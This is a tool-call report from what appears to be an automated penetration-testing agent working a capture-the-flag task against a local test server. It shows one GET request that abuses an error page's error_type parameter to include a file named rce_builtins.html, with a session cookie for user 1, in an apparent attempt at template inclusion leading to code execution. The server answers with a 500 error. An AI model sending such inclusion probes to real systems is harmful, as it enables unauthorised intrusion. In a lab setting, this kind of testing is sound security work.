# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: trigger_include_rce_builtins
- **Call ID**: 3ELBLoLf25sSXupLOePEnCrEES4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: flag
method: GET
query-params: error_type=images/rce_builtins.html&error_message=test
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/error
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32788/error)
[info] request packet (303 bytes):
GET /error?error_type=images%2Frce_builtins.html&error_message=test HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4


[info] remote 127.0.0.1:32788 is open
[info] dns: 200ns, connect: 156.559µs, server: 3.571295ms, total: 4.101173ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:303] saved to /home/djx/yakit-projects/temp/http-request-3409138301.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-865836949.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 05:58:35 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: flag
``````````

## STDERR

(empty)
